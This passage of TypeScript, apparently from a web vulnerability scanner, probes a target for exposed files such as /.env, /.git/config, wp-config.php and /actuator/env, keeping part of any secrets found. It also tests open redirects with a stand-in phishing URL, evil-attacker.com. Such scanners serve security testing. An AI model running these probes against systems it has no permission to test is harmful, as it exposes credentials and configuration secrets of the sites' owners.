        }
      } catch (e: any) {
        emitLog(`[RESULT] Connection error: ${e.message}`);
      }
      await delay(200);
    }
  });

  // ─── PHASE 11: Sensitive File & Endpoint Discovery ────────────
  await runPhase(11, "SENSITIVE FILE & ENDPOINT DISCOVERY", emitLog, async () => {
    const sensitiveFiles = [
      { path: "/.env", desc: "Environment variables (DB passwords, API keys)", indicators: ["DB_", "API_KEY", "SECRET", "PASSWORD", "DATABASE_URL", "REDIS_URL"] },
      { path: "/.git/config", desc: "Git configuration (repo URL, credentials)", indicators: ["[core]", "[remote", "repositoryformatversion"] },
      { path: "/.git/HEAD", desc: "Git HEAD reference", indicators: ["ref: refs/"] },
      { path: "/robots.txt", desc: "Robots.txt (hidden paths)", indicators: ["Disallow", "disallow", "User-agent"] },
      { path: "/.DS_Store", desc: "macOS directory metadata", indicators: [] },
      { path: "/server-status", desc: "Apache server status page", indicators: ["Apache Server Status", "Server Version"] },
      { path: "/wp-config.php", desc: "WordPress configuration", indicators: ["DB_NAME", "DB_PASSWORD", "DB_HOST"] },
      { path: "/phpinfo.php", desc: "PHP info page", indicators: ["phpinfo()", "PHP Version", "Configure Command"] },
      { path: "/api/swagger.json", desc: "Swagger/OpenAPI specification", indicators: ["swagger", "openapi", "paths"] },
      { path: "/api/docs", desc: "API documentation", indicators: ["swagger", "openapi", "redoc"] },
      { path: "/.well-known/security.txt", desc: "Security contact info", indicators: ["Contact:", "Expires:"] },
      { path: "/debug", desc: "Debug endpoint", indicators: ["debug", "stack", "trace"] },
      { path: "/actuator", desc: "Spring Boot Actuator", indicators: ["health", "info", "beans", "env"] },
      { path: "/actuator/env", desc: "Spring Boot environment variables", indicators: ["activeProfiles", "propertySources"] },
    ];

    for (const file of sensitiveFiles) {
      const fileUrl = new URL(file.path, targetUrl).toString();
      emitLog(`[SCRIPT] curl -sI "${fileUrl}"`);
      emitLog(`[ATTACK] Checking: ${file.path} — ${file.desc}`);
      await delay(300);

      try {
        const res = await fetch(fileUrl);
        if (res.status === 200) {
          const body = await res.text();
          const matched = file.indicators.find(ind => body.includes(ind));

          if (matched || file.indicators.length === 0) {
            emitLog(`[RESULT] HTTP 200 — File accessible! ${matched ? `Contains: "${matched}"` : ""}`);
            emitLog(`[FINDING] Sensitive file exposed: ${file.path}`);
            results.push({
              vulnerability: `Sensitive File Exposed: ${file.path}`,
              severity: file.path.includes(".env") || file.path.includes("wp-config") || file.path.includes("actuator/env") ? "Critical" : "Medium",
              description: `${file.desc} is publicly accessible. ${file.path === "/.env" ? "This file typically contains database passwords, API keys, and other secrets in plaintext." : `This file may reveal internal architecture, credentials, or hidden endpoints.`}`,
              evidence: `HTTP 200 on ${file.path}`,
              payloadSent: `GET ${fileUrl}`,
              extractedData: body.substring(0, 500),
              category: "Information Disclosure",
              cwe: "CWE-538",
              owasp: "A05:2021 Security Misconfiguration"
            });
          } else {
            emitLog(`[RESULT] HTTP 200 but content doesn't match expected indicators.`);
          }
        } else {
          emitLog(`[RESULT] HTTP ${res.status} — not accessible.`);
        }
      } catch (e: any) {
        emitLog(`[RESULT] Connection error: ${e.message}`);
      }
    }
  });

  // ─── PHASE 12: Open Redirect ──────────────────────────────────
  await runPhase(12, "OPEN REDIRECT TESTING", emitLog, async () => {
    const redirectParams = ["redirect", "next", "url", "return", "returnTo", "goto", "continue", "dest", "destination", "redir", "redirect_uri", "callback"];
    const evilUrl = "https://evil-attacker.com/phishing";

    for (const param of redirectParams) {
      const testUrl = new URL(targetUrl);
      testUrl.searchParams.set(param, evilUrl);
      emitLog(`[SCRIPT] curl -sI "${testUrl.toString()}" | grep -i location`);
      emitLog(`[ATTACK] Testing open redirect via ?${param}=${evilUrl}`);
      await delay(300);

      try {
        const res = await fetch(testUrl.toString(), { redirect: "manual" });
        const location = res.headers.get("location");

        if (location && location.includes("evil-attacker.com")) {
          emitLog(`[RESULT] Server redirected to: ${location}`);
          emitLog(`[FINDING] Confirmed: Open Redirect via ?${param}`);
          results.push({
            vulnerability: `Open Redirect (${param} parameter)`,
            severity: "Medium",
            description: `The server redirects users to arbitrary external URLs via the "${param}" parameter. Attackers use this to craft legitimate-looking phishing URLs: ${urlObj.hostname}/login?${param}=https://evil-attacker.com/fake-login`,
            evidence: `Redirected to: ${location}`,
            payloadSent: `GET ${testUrl.toString()}`,
            extractedData: `Location: ${location}`,
            category: "Open Redirect",
            cwe: "CWE-601",
            owasp: "A01:2021 Broken Access Control"
          });
        } else {
          emitLog(`[RESULT] No redirect to attacker domain.`);
        }
      } catch (e: any) {
        emitLog(`[RESULT] Connection error: ${e.message}`);
      }
    }
  });

  // ─── Summary ──────────────────────────────────────────────────
  await delay(800);
  emitLog(`\n[SYSTEM] ╔══════════════════════════════════════════════════╗`);
  emitLog(`[SYSTEM] ║  SCAN COMPLETE                                   ║`);
  emitLog(`[SYSTEM] ╚══════════════════════════════════════════════════╝`);

  const critCount = results.filter(r => r.severity === "Critical").length;
  const highCount = results.filter(r => r.severity === "High").length;
  const medCount = results.filter(r => r.severity === "Medium").length;
  const lowCount = results.filter(r => r.severity === "Low").length;
  const infoCount = results.filter(r => r.severity === "Info").length;

  emitLog(`[SYSTEM] Total findings: ${results.length}`);
  emitLog(`[SYSTEM]   🔴 Critical: ${critCount}`);
  emitLog(`[SYSTEM]   🟠 High: ${highCount}`);
  emitLog(`[SYSTEM]   🟡 Medium: ${medCount}`);
  emitLog(`[SYSTEM]   🔵 Low: ${lowCount}`);
  emitLog(`[SYSTEM]   ⚪ Info: ${infoCount}`);
  emitLog(`[SYSTEM] Engine shutting down.`);

  return results;
}
